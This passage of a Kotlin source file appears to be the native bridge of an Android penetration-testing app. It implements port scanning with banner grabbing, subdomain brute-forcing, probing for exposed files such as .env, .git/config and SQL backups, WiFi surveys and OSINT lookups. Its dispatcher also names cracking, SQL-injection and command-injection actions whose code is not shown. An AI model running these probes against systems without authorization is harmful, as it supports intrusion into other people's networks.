package com.pentoolkit.app

import android.Manifest
import android.content.Context
import android.content.pm.ApplicationInfo
import android.content.pm.PackageInfo
import android.content.pm.PackageManager
import android.net.wifi.ScanResult
import android.net.wifi.WifiManager
import android.os.Build
import android.webkit.JavascriptInterface
import android.webkit.WebView
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject
import org.xbill.DNS.ExtendedResolver
import org.xbill.DNS.Lookup
import org.xbill.DNS.Record
import org.xbill.DNS.Type
import java.net.HttpURLConnection
import java.net.InetAddress
import java.net.InetSocketAddress
import java.net.Socket
import java.net.URL
import java.net.UnknownHostException
import java.security.MessageDigest
import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicReference
import javax.crypto.Mac
import javax.crypto.SecretKeyFactory
import javax.crypto.spec.PBEKeySpec
import javax.crypto.spec.SecretKeySpec
import javax.net.ssl.HttpsURLConnection
import javax.net.ssl.SSLContext
import javax.net.ssl.X509TrustManager

/**
 * Ponte JavaScript -> Kotlin. O JS chama PenNative.call(action, paramsJson, callId);
 * o trabalho roda numa thread pool e o resultado volta ao JS via window.__penResolve.
 *
 * USO AUTORIZADO SOMENTE - as funcoes de rede geram trafego ao alvo.
 */
class NativeBridge(private val webView: WebView) {

    private val pool = Executors.newFixedThreadPool(16)

    private val commonPorts = linkedMapOf(
        21 to "FTP", 22 to "SSH", 23 to "Telnet", 25 to "SMTP", 53 to "DNS",
        80 to "HTTP", 110 to "POP3", 111 to "RPC", 135 to "MSRPC", 139 to "NetBIOS",
        143 to "IMAP", 443 to "HTTPS", 445 to "SMB", 993 to "IMAPS", 995 to "POP3S",
        1433 to "MSSQL", 1521 to "Oracle", 2049 to "NFS", 2375 to "Docker",
        3000 to "Node/Dev", 3306 to "MySQL", 3389 to "RDP", 5432 to "PostgreSQL",
        5601 to "Kibana", 5900 to "VNC", 6379 to "Redis", 8000 to "HTTP-alt",
        8080 to "HTTP-Proxy", 8443 to "HTTPS-alt", 9200 to "Elasticsearch",
        27017 to "MongoDB"
    )

    private val securityHeaders = linkedMapOf(
        "Strict-Transport-Security" to "Forca HTTPS (HSTS).",
        "Content-Security-Policy" to "Mitiga XSS e injecao de conteudo.",
        "X-Frame-Options" to "Protege contra clickjacking.",
        "X-Content-Type-Options" to "Impede MIME sniffing.",
        "Referrer-Policy" to "Controla o header Referer enviado.",
        "Permissions-Policy" to "Restringe APIs do navegador.",
        "X-XSS-Protection" to "Filtro XSS legado."
    )

    private val techHints = linkedMapOf(
        "Server" to "Servidor web", "X-Powered-By" to "Framework/linguagem",
        "X-AspNet-Version" to "ASP.NET", "X-Generator" to "Gerador/CMS",
        "Via" to "Proxy/CDN", "CF-RAY" to "Cloudflare", "X-Drupal-Cache" to "Drupal"
    )

    private val subWordlist = listOf(
        "www", "mail", "ftp", "webmail", "smtp", "pop", "imap", "ns1", "ns2",
        "dns", "vpn", "remote", "portal", "admin", "dev", "test", "staging",
        "stage", "uat", "qa", "demo", "beta", "api", "app", "apps", "mobile",
        "m", "cdn", "static", "assets", "img", "media", "files", "download",
        "docs", "wiki", "blog", "news", "shop", "store", "secure", "login",
        "auth", "sso", "id", "account", "my", "dashboard", "panel", "cpanel",
        "git", "gitlab", "jenkins", "ci", "jira", "db", "backup", "old", "new",
        "internal", "intranet", "corp", "cloud", "storage", "monitor", "grafana",
        "kibana", "status", "gw", "gateway", "proxy", "fw", "email", "support",
        "help", "crm", "erp", "hr"
    )

    private val dirPaths = listOf(
        "admin", "administrator", "login", "wp-admin", "wp-login.php",
        "phpmyadmin", "dashboard", "panel", "cpanel", "webmail", "robots.txt",
        "sitemap.xml", ".git/config", ".env", "config.php", "config.json",
        "backup.zip", "backup.sql", "db.sql", "dump.sql", "api", "api/v1",
        "graphql", "swagger", "api-docs", "actuator/health", "server-status",
        "phpinfo.php", "info.php", "test.php", "uploads/", "files", "logs",
        ".htaccess", "web.config", "readme.md", "composer.json", "package.json"
    )

    private val interestingStatus = setOf(200, 201, 202, 203, 204, 301, 302, 307, 401, 403, 500)

    init {
        // Usa resolvedores publicos (Android nao tem /etc/resolv.conf confiavel).
        try {
            val res = ExtendedResolver(arrayOf("1.1.1.1", "8.8.8.8"))
            Lookup.setDefaultResolver(res)
        } catch (_: Exception) {
        }
    }

    // ---------------------------------------------------------------- Dispatcher
    @JavascriptInterface
    fun call(action: String, paramsJson: String, callId: String) {
        // VPN precisa de diálogo de consentimento na Activity (UI thread) antes de
        // responder; os dois casos abaixo resolvem a promise fora do fluxo padrão.
        if (action == "vpnstart") {
            val activity = webView.context as? MainActivity
            if (activity == null) {
                resolve(callId, JSONObject().put("ok", false).put("error", "Contexto invalido.").toString())
            } else {
                webView.post { activity.requestVpnPermission(callId) }
            }
            return
        }
        if (action == "vpnstop") {
            pool.execute {
                val ctx = webView.context.applicationContext
                ctx.stopService(android.content.Intent(ctx, DnsMonitorVpnService::class.java))
                resolve(callId, JSONObject().put("ok", true).put("data", JSONObject()).toString())
            }
            return
        }
        pool.execute {
            val response = JSONObject()
            try {
                val p = if (paramsJson.isBlank()) JSONObject() else JSONObject(paramsJson)
                val data: Any = when (action) {
                    "portscan" -> portscan(p)
                    "dns" -> dns(p)
                    "whois" -> whois(p)
                    "headers" -> headers(p)
                    "subdomain" -> subdomain(p)
                    "dirscan" -> dirscan(p)
                    "hashes" -> hashes(p)
                    "wifiscan" -> wifiScan()
                    "cvesearch" -> cveSearch(p)
                    "osint" -> osint(p)
                    "ipinfo" -> ipinfo(p)
                    "crawl" -> crawl(p)
                    "landiscover" -> landiscover()
                    "username" -> usernameHunt(p)
                    "tlsaudit" -> tlsAudit(p)
                    "takeover" -> takeover(p)
                    "cmsscan" -> cmsScan(p)
                    "misconfig" -> misconfig(p)
                    "httpreq" -> httpReq(p)
                    "netcat" -> netcat(p)
                    "fuzz" -> fuzz(p)
                    "savereport" -> saveReport(p)
                    "wpacrack" -> wpaCrack(p, callId)
                    "servicedetect" -> serviceDetect(p)
                    "whatweb" -> whatweb(p)
                    "wafdetect" -> wafDetect(p)
                    "nikto" -> nikto(p)
                    "wpscan" -> wpScan(p)
                    "axfr" -> axfr(p)
                    "bruteforce" -> bruteforce(p)
                    "sqli" -> sqli(p)
                    "hashcrack" -> hashCrack(p)
                    "cewl" -> cewl(p)
                    "sslscan" -> sslScan(p)
                    "apklist" -> apkList(p)
                    "jwtcrack" -> jwtCrack(p)
                    "xsstest" -> xssTest(p)
                    "cmdinject" -> cmdInject(p)
                    "dnstwist" -> dnsTwist(p)
                    "revdns" -> revDns(p)
                    "tlsversions" -> tlsVersions(p)
                    "exposed" -> exposed(p)
                    "redirect" -> redirectTest(p)
                    "graphql" -> graphqlProbe(p)
                    "spf" -> spfCheck(p)
                    "ssrfcloud" -> ssrfCloud(p)
                    "blescan" -> bleScan(p)
                    "vpnlog" -> vpnLog()
                    "rdap" -> rdap(p)
                    "breach" -> breach(p)
                    "pwpwned" -> pwpwned(p)
                    "favicon" -> favicon(p)
                    "libscan" -> libscan(p)
                    "wellknown" -> wellknown(p)
                    "ipv6scan" -> ipv6scan(p)
                    "deviceaudit" -> deviceAudit()
                    "smbshares" -> smbShares(p)
                    "snmpwalk" -> snmpWalk(p)
                    else -> throw IllegalArgumentException("Acao desconhecida: $action")
                }
                response.put("ok", true)
                response.put("data", data)
            } catch (e: Exception) {
                response.put("ok", false)
                response.put("error", e.message ?: e.toString())
            }
            resolve(callId, response.toString())
        }
    }

    private fun resolve(callId: String, payload: String) {
        val js = "window.__penResolve(${JSONObject.quote(callId)}, ${JSONObject.quote(payload)});"
        webView.post { webView.evaluateJavascript(js, null) }
    }

    // Fluxo especial (exiftool): abre o seletor de arquivo (SAF) na UI thread.
    // A MainActivity lê o EXIF e resolve a promise pelo mesmo callId.
    @JavascriptInterface
    fun pickExif(callId: String) {
        webView.post {
            val act = webView.context as? MainActivity
            if (act != null) act.pickImageForExif(callId)
            else resolve(callId, "{\"ok\":false,\"error\":\"Activity indisponível.\"}")
        }
    }

    // Fluxo especial (strings/binwalk/carve): abre o seletor de QUALQUER arquivo
    // (SAF) na UI thread. A MainActivity le os bytes e chama processPickedFile(),
    // que faz a analise pesada fora da UI thread (pool), igual as demais acoes.
    @JavascriptInterface
    fun pickFile(callId: String, mode: String) {
        webView.post {
            val act = webView.context as? MainActivity
            if (act != null) act.pickFileForAnalysis(callId, mode)
            else resolve(callId, "{\"ok\":false,\"error\":\"Activity indisponível.\"}")
        }
    }

    /** Chamado pela MainActivity apos ler os bytes do arquivo escolhido via SAF. */
    fun processPickedFile(callId: String, mode: String, bytes: ByteArray, name: String) {
        pool.execute {
            val response = JSONObject()
            try {
                if (bytes.size > MAX_FILE_BYTES) {
                    throw IllegalArgumentException("Arquivo muito grande (máx ${MAX_FILE_BYTES / 1_000_000}MB).")
                }
                val data: JSONObject = when (mode) {
                    "strings" -> extractStrings(bytes, name)
                    "binwalk" -> binwalkScan(bytes, name)
                    "carve" -> carveFiles(bytes, name)
                    else -> throw IllegalArgumentException("Modo desconhecido: $mode")
                }
                response.put("ok", true)
                response.put("data", data)
            } catch (e: Exception) {
                response.put("ok", false)
                response.put("error", e.message ?: e.toString())
            }
            resolve(callId, response.toString())
        }
    }

    // ------------------------------------------------------------------ Portscan
    private fun portscan(p: JSONObject): JSONObject {
        val host = cleanHost(p.optString("host"))
        if (host.isEmpty()) throw IllegalArgumentException("Host nao informado.")
        val ip = try {
            InetAddress.getByName(host).hostAddress ?: host
        } catch (e: UnknownHostException) {
            throw IllegalArgumentException("Nao foi possivel resolver o host '$host'.")
        }

        val ports = parsePorts(p.optString("ports")) ?: commonPorts.keys.sorted()
        val open = JSONArray()
        val results = ports.map { port ->
            pool.submit<JSONObject?> { scanPort(ip, port) }
        }.mapNotNull { it.get() }.sortedBy { it.getInt("port") }
        results.forEach { open.put(it) }

        return JSONObject().apply {
            put("host", host); put("ip", ip); put("open_ports", open)
        }
    }

    private fun scanPort(ip: String, port: Int): JSONObject? {
        return try {
            Socket().use { s ->
                s.connect(InetSocketAddress(ip, port), 800)
                var banner = ""
                try {
                    s.soTimeout = 900
                    val buf = ByteArray(128)
                    val n = s.getInputStream().read(buf)
                    if (n > 0) banner = String(buf, 0, n).trim().replace(Regex("[\\r\\n]+"), " ")
                } catch (_: Exception) {
                }
                JSONObject().apply {
                    put("port", port)
                    put("service", commonPorts[port] ?: "desconhecido")
                    put("banner", banner)
                }
            }
        } catch (_: Exception) {
            null
        }
    }

    // ----------------------------------------------------------------------- DNS
    private fun dns(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        val types = linkedMapOf(
            "A" to Type.A, "AAAA" to Type.AAAA, "MX" to Type.MX,
            "NS" to Type.NS, "TXT" to Type.TXT, "CNAME" to Type.CNAME, "SOA" to Type.SOA
        )
        val out = JSONObject()
        for ((name, type) in types) {
            val arr = JSONArray()
            try {
                val recs: Array<Record>? = Lookup(domain, type).run()
                recs?.forEach { arr.put(it.rdataToString()) }
            } catch (_: Exception) {
            }
            out.put(name, arr)
        }
        return out
    }

    // --------------------------------------------------------------------- WHOIS
    private fun whois(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        val tld = domain.substringAfterLast('.')
        val servers = mapOf(
            "com" to "whois.verisign-grs.com", "net" to "whois.verisign-grs.com",
            "org" to "whois.pir.org", "io" to "whois.nic.io",
            "br" to "whois.registro.br", "dev" to "whois.nic.google",
            "app" to "whois.nic.google"
        )
        var server = servers[tld] ?: "whois.iana.org"
        var raw = queryWhois(server, domain)
        // Segue o WHOIS autoritativo do registrar, se houver.
        Regex("(?i)whois server:\\s*(\\S+)").find(raw)?.groupValues?.get(1)?.let { ref ->
            if (ref.isNotBlank() && ref != server) {
                try {
                    raw = queryWhois(ref, domain); server = ref
                } catch (_: Exception) {
                }
            }
        }
        return JSONObject().apply {
            put("domain", domain); put("server", server); put("raw", raw)
        }
    }

    private fun queryWhois(server: String, domain: String): String {
        Socket().use { s ->
            s.connect(InetSocketAddress(server, 43), 8000)
            s.soTimeout = 8000
            s.getOutputStream().write("$domain\r\n".toByteArray())
            s.getOutputStream().flush()
            return s.getInputStream().readBytes().toString(Charsets.UTF_8)
        }
    }

    // ------------------------------------------------------------------- Headers
    private fun headers(p: JSONObject): JSONObject {
        var url = p.optString("url").trim()
        if (url.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!url.startsWith("http://") && !url.startsWith("https://")) url = "https://$url"

        val conn = openConn(url)
        conn.requestMethod = "GET"
        conn.instanceFollowRedirects = true
        conn.connectTimeout = 8000
        conn.readTimeout = 8000
        conn.setRequestProperty("User-Agent", "Mozilla/5.0 (PenToolkit)")
        val status = conn.responseCode
        val finalUrl = conn.url.toString()

        val allHeaders = JSONObject()
        val present = JSONObject()
        val missing = JSONObject()
        val tech = JSONObject()

        val map = conn.headerFields
        for ((k, v) in map) {
            if (k == null) continue
            allHeaders.put(k, v.joinToString(", "))
        }
        for ((h, desc) in securityHeaders) {
            val value = headerIgnoreCase(map, h)
            if (value != null) present.put(h, value) else missing.put(h, desc)
        }
        for ((h, label) in techHints) {
            val value = headerIgnoreCase(map, h)
            if (value != null) tech.put(label, value)
        }
        conn.disconnect()

        var score = 0
        for ((h, w) in headerWeights) if (present.has(h)) score += w
        val grade = when {
            score >= 90 -> "A"; score >= 75 -> "B"; score >= 50 -> "C"; score >= 25 -> "D"; else -> "F"
        }
        val cspValue = present.optString("Content-Security-Policy", "")
        val clickjackVuln = !present.has("X-Frame-Options") && !cspValue.contains("frame-ancestors", true)

        return JSONObject().apply {
            put("final_url", finalUrl)
            put("status_code", status)
            put("headers", allHeaders)
            put("security_present", present)
            put("security_missing", missing)
            put("technologies", tech)
            put("score", score)
            put("grade", grade)
            put("clickjack_vulnerable", clickjackVuln)
        }
    }

    // Pesos usados para a nota (A-F) de Security Headers; soma maxima = 100.
    private val headerWeights = linkedMapOf(
        "Content-Security-Policy" to 25,
        "Strict-Transport-Security" to 15,
        "X-Frame-Options" to 15,
        "Permissions-Policy" to 15,
        "X-Content-Type-Options" to 10,
        "Referrer-Policy" to 10,
        "X-XSS-Protection" to 10
    )

    // ----------------------------------------------------------------- Subdomain
    private fun subdomain(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        val found = JSONArray()
        val results = subWordlist.map { w ->
            pool.submit<JSONObject?> {
                try {
                    val ip = InetAddress.getByName("$w.$domain").hostAddress
                    JSONObject().apply { put("subdomain", "$w.$domain"); put("ip", ip) }
                } catch (_: Exception) {
                    null
                }
            }
        }.mapNotNull { it.get() }.sortedBy { it.getString("subdomain") }
        results.forEach { found.put(it) }
        return JSONObject().apply {
            put("domain", domain); put("found", found); put("tested", subWordlist.size)
        }
    }

    // ------------------------------------------------------------------ Dirscan
    private fun dirscan(p: JSONObject): JSONObject {
        var base = p.optString("url").trim()
        if (base.isEmpty()) throw IllegalArgumentException("URL base nao informada.")
        if (!base.startsWith("http://") && !base.startsWith("https://")) base = "https://$base"
        val root = base.trimEnd('/')

        val found = JSONArray()
        val results = dirPaths.map { path ->
            pool.submit<JSONObject?> { probePath(root, path) }
        }.mapNotNull { it.get() }
            .sortedWith(compareBy({ it.getInt("status") }, { it.getString("path") }))
        results.forEach { found.put(it) }

        return JSONObject().apply {
            put("base", root); put("found", found); put("tested", dirPaths.size)
        }
    }

    private fun probePath(root: String, path: String): JSONObject? {
        return try {
            val url = "$root/${path.trimStart('/')}"
            val conn = openConn(url)
            conn.requestMethod = "GET"
            conn.instanceFollowRedirects = false
            conn.connectTimeout = 6000
            conn.readTimeout = 6000
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (PenToolkit)")
            val status = conn.responseCode
            val size = conn.contentLength
            conn.disconnect()
            if (status in interestingStatus) {
                JSONObject().apply {
                    put("path", path); put("url", url); put("status", status)
                    put("size", if (size >= 0) size else 0)
                }
            } else null
        } catch (_: Exception) {
            null
        }
    }

    // ------------------------------------------------------------------- Hashes
    private fun hashes(p: JSONObject): JSONObject {
        val text = p.optString("text")
        val bytes = text.toByteArray(Charsets.UTF_8)
        fun digest(algo: String) = MessageDigest.getInstance(algo)
            .digest(bytes).joinToString("") { "%02x".format(it) }
        return JSONObject().apply {
            put("md5", digest("MD5"))
            put("sha1", digest("SHA-1"))
            put("sha256", digest("SHA-256"))
            put("sha512", digest("SHA-512"))
        }
    }

    // ----------------------------------------------------------- WiFi Recon/Audit
    // Prefixos OUI (3 primeiros octetos do MAC) -> fabricante comum de APs/roteadores.
    private val ouiVendors = mapOf(
        "E4:F4:C6" to "Netgear", "A0:63:91" to "Netgear", "9C:3D:CF" to "Netgear",
        "C0:3F:0E" to "Netgear", "00:1D:D8" to "Microsoft", "F8:1A:67" to "TP-Link",
        "50:C7:BF" to "TP-Link", "AC:84:C6" to "TP-Link", "C4:6E:1F" to "TP-Link",
        "60:32:B1" to "TP-Link", "18:A6:F7" to "TP-Link", "00:14:BF" to "Cisco/Linksys",
        "C0:C1:C0" to "Cisco", "00:0C:29" to "VMware", "B8:27:EB" to "Raspberry Pi",
        "DC:A6:32" to "Raspberry Pi", "E8:DE:27" to "TP-Link", "44:D9:E7" to "Ubiquiti",
        "FC:EC:DA" to "Ubiquiti", "78:8A:20" to "Ubiquiti", "00:18:0A" to "Cisco Meraki",
        "88:DC:96" to "EnGenius", "F0:9F:C2" to "Ubiquiti", "24:A4:3C" to "Ubiquiti",
        "D8:0D:17" to "TP-Link", "10:BE:F5" to "D-Link", "1C:BD:B9" to "D-Link",
        "34:97:F6" to "Asus", "AC:9E:17" to "Asus", "04:D4:C4" to "Asus",
        "C8:3A:35" to "Tenda", "20:A6:CD" to "Comfast/HP", "00:26:5A" to "D-Link",
        "40:16:7E" to "Asus", "70:4F:57" to "TP-Link", "98:DA:C4" to "Ruckus"
    )

    private fun wifiScan(): JSONObject {
        val ctx = webView.context.applicationContext
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.ACCESS_FINE_LOCATION)
            != PackageManager.PERMISSION_GRANTED
        ) {
            throw IllegalStateException(
                "Permissao de localizacao negada. O Android exige localizacao para " +
                    "listar redes WiFi. Conceda a permissao nas configuracoes do app."
            )
        }
        val wifi = ctx.getSystemService(Context.WIFI_SERVICE) as? WifiManager
            ?: throw IllegalStateException("WifiManager indisponivel neste dispositivo.")
        if (!wifi.isWifiEnabled) {
            throw IllegalStateException("O WiFi esta desligado. Ligue o WiFi e tente de novo.")
        }

        // Dispara um novo scan (best-effort; sujeito a throttling do Android) e le o cache.
        @Suppress("DEPRECATION")
        try {
            wifi.startScan()
        } catch (_: Exception) {
        }

        @Suppress("DEPRECATION")
        val results: List<ScanResult> = try {
            wifi.scanResults ?: emptyList()
        } catch (e: SecurityException) {
            throw IllegalStateException("Sem permissao para ler resultados de scan: ${e.message}")
        }

        val networks = JSONArray()
        var open = 0; var weak = 0
        results.sortedByDescending { it.level }.forEach { r ->
            @Suppress("DEPRECATION")
            val ssidRaw = r.SSID ?: ""
            val ssid = if (ssidRaw.isBlank()) "<oculto>" else ssidRaw
            val caps = r.capabilities ?: ""
            val sec = securityOf(caps)
            val wps = caps.contains("WPS", ignoreCase = true)
            val risk = riskOf(sec, wps)
            if (sec == "Aberta") open++
            if (risk == "critico" || risk == "alto") weak++

            val bssid = r.BSSID ?: ""
            networks.put(JSONObject().apply {
                put("ssid", ssid)
                put("bssid", bssid)
                put("vendor", vendorOf(bssid))
                put("rssi", r.level)
                put("quality", signalQuality(r.level))
                put("channel", channelOf(r.frequency))
                put("band", bandOf(r.frequency))
                put("frequency", r.frequency)
                put("security", sec)
                put("wps", wps)
                put("risk", risk)
            })
        }

        return JSONObject().apply {
            put("count", results.size)
            put("open", open)
            put("weak", weak)
            put("networks", networks)
        }
    }

    private fun securityOf(caps: String): String {
        val c = caps.uppercase()
        return when {
            c.contains("WPA3") || c.contains("SAE") -> "WPA3"
            c.contains("EAP") -> "WPA2-Enterprise"
            c.contains("RSN") || c.contains("WPA2") -> "WPA2-PSK"
            c.contains("WPA") -> "WPA (v1)"
            c.contains("WEP") -> "WEP"
            else -> "Aberta"
        }
    }

    private fun riskOf(sec: String, wps: Boolean): String = when {
        sec == "Aberta" -> "critico"
        sec == "WEP" -> "critico"
        sec == "WPA (v1)" -> "alto"
        wps -> "medio"
        sec == "WPA2-PSK" || sec == "WPA2-Enterprise" -> "baixo"
        sec == "WPA3" -> "otimo"
        else -> "medio"
    }

    private fun channelOf(freq: Int): Int = when {
        freq == 2484 -> 14
        freq in 2412..2472 -> (freq - 2412) / 5 + 1
        freq in 5150..5895 -> (freq - 5000) / 5
        freq in 5955..7115 -> (freq - 5950) / 5   // 6 GHz (WiFi 6E)
        else -> 0
    }

    private fun bandOf(freq: Int): String = when {
        freq < 2500 -> "2.4 GHz"
        freq < 5900 -> "5 GHz"
        else -> "6 GHz"
    }

    private fun signalQuality(rssi: Int): Int =
        when {
            rssi <= -100 -> 0
            rssi >= -50 -> 100
            else -> 2 * (rssi + 100)
        }

    private fun vendorOf(bssid: String): String {
        if (bssid.length < 8) return "—"
        val oui = bssid.substring(0, 8).uppercase()
        return ouiVendors[oui] ?: "—"
    }

    // --------------------------------------------------------------- CVE Search
    // Consulta a NVD (NIST) por palavra-chave (produto/sistema/protocolo/falha)
    // ou por CVE-ID especifico. API publica, sem chave (rate-limit ~5 req/30s).
    private fun cveSearch(p: JSONObject): JSONObject {
        val query = p.optString("query").trim()
        if (query.isEmpty())
            throw IllegalArgumentException("Informe um termo, produto, protocolo ou CVE-ID.")
        val exact = p.optBoolean("exact", false)
        val base = "https://services.nvd.nist.gov/rest/json/cves/2.0"

        val isCveId = Regex("(?i)^CVE-\\d{4}-\\d{3,7}$").matches(query)
        val url = if (isCveId) {
            "$base?cveId=${query.uppercase()}"
        } else {
            val enc = java.net.URLEncoder.encode(query, "UTF-8")
            "$base?keywordSearch=$enc&resultsPerPage=30" + if (exact) "&keywordExactMatch" else ""
        }

        val conn = URL(url).openConnection() as HttpURLConnection
        conn.connectTimeout = 15000
        conn.readTimeout = 25000
        conn.setRequestProperty("User-Agent", "PenToolkit/1.0")
        conn.setRequestProperty("Accept", "application/json")
        val code = conn.responseCode
        if (code == 403 || code == 429) {
            conn.disconnect()
            throw IllegalStateException("Limite de requisicoes da NVD atingido. Aguarde ~30s e tente de novo.")
        }
        if (code != 200) {
            conn.disconnect()
            throw IllegalStateException("NVD retornou HTTP $code.")
        }
        val body = conn.inputStream.readBytes().toString(Charsets.UTF_8)
        conn.disconnect()

        val root = JSONObject(body)
        val total = root.optInt("totalResults", 0)
        val vulns = root.optJSONArray("vulnerabilities") ?: JSONArray()

        val list = ArrayList<JSONObject>()
        for (i in 0 until vulns.length()) {
            val cve = vulns.getJSONObject(i).optJSONObject("cve") ?: continue
            val id = cve.optString("id")
            val published = cve.optString("published").take(10)

            var desc = ""
            cve.optJSONArray("descriptions")?.let { ds ->
                for (j in 0 until ds.length()) {
                    val d = ds.getJSONObject(j)
                    if (d.optString("lang") == "en") { desc = d.optString("value"); break }
                }
            }

            var score = -1.0
            var severity = ""
            val metrics = cve.optJSONObject("metrics")
            if (metrics != null) {
                val v3 = metrics.optJSONArray("cvssMetricV31") ?: metrics.optJSONArray("cvssMetricV30")
                val v2 = metrics.optJSONArray("cvssMetricV2")
                if (v3 != null && v3.length() > 0) {
                    v3.getJSONObject(0).optJSONObject("cvssData")?.let {
                        score = it.optDouble("baseScore", -1.0)
                        severity = it.optString("baseSeverity")
                    }
                } else if (v2 != null && v2.length() > 0) {
                    val e = v2.getJSONObject(0)
                    e.optJSONObject("cvssData")?.let { score = it.optDouble("baseScore", -1.0) }
                    severity = e.optString("baseSeverity")
                }
            }

            list.add(JSONObject().apply {
                put("id", id)
                put("score", score)
                put("severity", severity.ifEmpty { severityFromScore(score) })
                put("published", published)
                put("description", desc)
                put("url", "https://nvd.nist.gov/vuln/detail/$id")
            })
        }
        list.sortByDescending { it.optDouble("score", -1.0) }

        val results = JSONArray()
        list.forEach { results.put(it) }
        return JSONObject().apply {
            put("total", total)
            put("shown", results.length())
            put("query", query)
            put("results", results)
        }
    }

    private fun severityFromScore(s: Double): String = when {
        s < 0 -> "—"
        s == 0.0 -> "NONE"
        s < 4.0 -> "LOW"
        s < 7.0 -> "MEDIUM"
        s < 9.0 -> "HIGH"
        else -> "CRITICAL"
    }

    // ------------------------------------------------------- Coleta OSINT passiva
    // crt.sh (subdominios via CT), enriquecimento de IP (ip-api) e Wayback Machine.
    private fun osint(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        val result = JSONObject().apply { put("domain", domain) }

        // Subdominios via Certificate Transparency (crt.sh).
        val subs = sortedSetOf<String>()
        try {
            val (code, body) = httpGet("https://crt.sh/?q=%25.$domain&output=json", 20000)
            if (code == 200 && body.isNotBlank()) {
                val arr = JSONArray(body)
                for (i in 0 until arr.length()) {
                    arr.getJSONObject(i).optString("name_value").split("\n").forEach { n ->
                        val h = n.trim().lowercase().removePrefix("*.")
                        if (h.isNotEmpty() && h.endsWith(domain)) subs.add(h)
                    }
                }
            }
        } catch (_: Exception) {
        }
        result.put("subdomains", JSONArray().also { a -> subs.forEach { a.put(it) } })

        // Enriquecimento de IP (resolve + ip-api.com).
        val ipInfo = JSONObject()
        try {
            val ip = InetAddress.getByName(domain).hostAddress ?: ""
            ipInfo.put("ip", ip)
            val (code, body) = httpGet(
                "http://ip-api.com/json/$ip?fields=status,country,city,isp,org,as,reverse", 12000
            )
            if (code == 200) {
                val j = JSONObject(body)
                if (j.optString("status") == "success") {
                    ipInfo.put("country", j.optString("country"))
                    ipInfo.put("city", j.optString("city"))
                    ipInfo.put("isp", j.optString("isp"))
                    ipInfo.put("org", j.optString("org"))
                    ipInfo.put("asn", j.optString("as"))
                    ipInfo.put("reverse", j.optString("reverse"))
                }
            }
        } catch (_: Exception) {
        }
        result.put("ip_info", ipInfo)

        // URLs historicas (Wayback Machine / Archive.org CDX).
        val urls = JSONArray()
        try {
            val (code, body) = httpGet(
                "http://web.archive.org/cdx/search/cdx?url=$domain/*&output=json&fl=original&collapse=urlkey&limit=150",
                20000
            )
            if (code == 200 && body.isNotBlank()) {
                val arr = JSONArray(body)
                for (i in 1 until arr.length()) {  // linha 0 e o cabecalho
                    val row = arr.optJSONArray(i)
                    if (row != null && row.length() > 0) urls.put(row.getString(0))
                }
            }
        } catch (_: Exception) {
        }
        result.put("wayback", urls)
        return result
    }

    // ------------------------------------------- IP Info (multi-fonte + datacenter)
    // Consulta varios geolocalizadores de IP em paralelo (cada um usa base de dados
    // propria, por isso podem divergir em cidade/pais) e tenta identificar se o IP
    // pertence a um provedor de hospedagem/VPS/cloud (Hostinger, AWS, OVH, etc.) em
    // vez de um IP residencial, combinando as flags das APIs com um dicionario de
    // nomes conhecidos de provedores.
    private val hostingKeywords = listOf(
        "hostinger", "digitalocean", "digital ocean", "amazon", "aws ", "amazonaws",
        "google cloud", "google llc", "microsoft", "azure", "ovh", "hetzner",
        "linode", "akamai connected cloud", "vultr", "contabo", "scaleway", "upcloud",
        "oracle cloud", "ionos", "1&1", "godaddy", "namecheap", "datacamp",
        "m247", "leaseweb", "alibaba", "tencent", "dreamhost", "bluehost",
        "a2 hosting", "inmotion", "liquid web", "rackspace", "softlayer",
        "ibm cloud", "cloudflare", "fastly", "quadranet", "psychz", "colocrossing",
        "clouvider", "hivelocity", "zenlayer", "virmach", "ramnode", "buyvm",
        "time4vps", "cherry servers", "g-core", "yandex", "selectel", "firstvds",
        "timeweb", "beget", "reg.ru", "choopa", "frantech", "greencloud",
        "shock hosting", "ponynet", "kamatera", "servers.com", "web werks",
        "nforce", "worldstream", "serverius", "host europe", "interserver",
        "vps", "cloud server", "data center", "datacenter", "colocation", "hosting"
    )

    private fun ipinfo(p: JSONObject): JSONObject {
        val raw = cleanHost(p.optString("ip"))
        if (raw.isEmpty()) throw IllegalArgumentException("Informe um IP ou host.")
        val ip = try {
            InetAddress.getByName(raw).hostAddress ?: raw
        } catch (_: Exception) {
            raw
        }

        val futures = listOf(
            pool.submit<JSONObject?> { ipInfoSourceIpApiCom(ip) },
            pool.submit<JSONObject?> { ipInfoSourceIpWhoIs(ip) },
            pool.submit<JSONObject?> { ipInfoSourceIpApiCo(ip) },
            pool.submit<JSONObject?> { ipInfoSourceFreeIpApi(ip) }
        )
        val torFuture = pool.submit<Boolean> { ipInfoTorCheck(ip) }
        val results = futures.mapNotNull { try { it.get() } catch (_: Exception) { null } }
        val sources = JSONArray()
        results.forEach { sources.put(it) }
        val isTorExit = try { torFuture.get() } catch (_: Exception) { false }

        val countries = results.mapNotNull { it.optString("country").trim().ifEmpty { null } }
        val divergent = countries.toSet().size > 1

        val reasons = mutableListOf<String>()
        var providerGuess: String? = null
        val apiHosting = results.any { it.optBoolean("hosting", false) }
        if (apiHosting) reasons.add("Marcado como hosting/datacenter por ao menos uma fonte")
        val apiProxy = results.any { it.optBoolean("proxy", false) }
        if (apiProxy) reasons.add("Marcado como proxy/VPN por ao menos uma fonte")
        if (isTorExit) reasons.add("IP e um relay/no de saida Tor conhecido (onionoo.torproject.org)")

        val haystack = results.joinToString(" ") { r ->
            listOf("org", "isp", "asname", "reverse").joinToString(" ") { k -> r.optString(k) }
        }.lowercase()
        for (kw in hostingKeywords) {
            if (haystack.contains(kw)) {
                if (providerGuess == null) providerGuess = kw.trim()
                reasons.add("Nome do provedor/ASN contem \"${kw.trim()}\"")
            }
        }

        return JSONObject().apply {
            put("input", raw)
            put("ip", ip)
            put("sources", sources)
            put("divergent_location", divergent)
            put("hosting", JSONObject().apply {
                put("likely_datacenter", apiHosting || providerGuess != null)
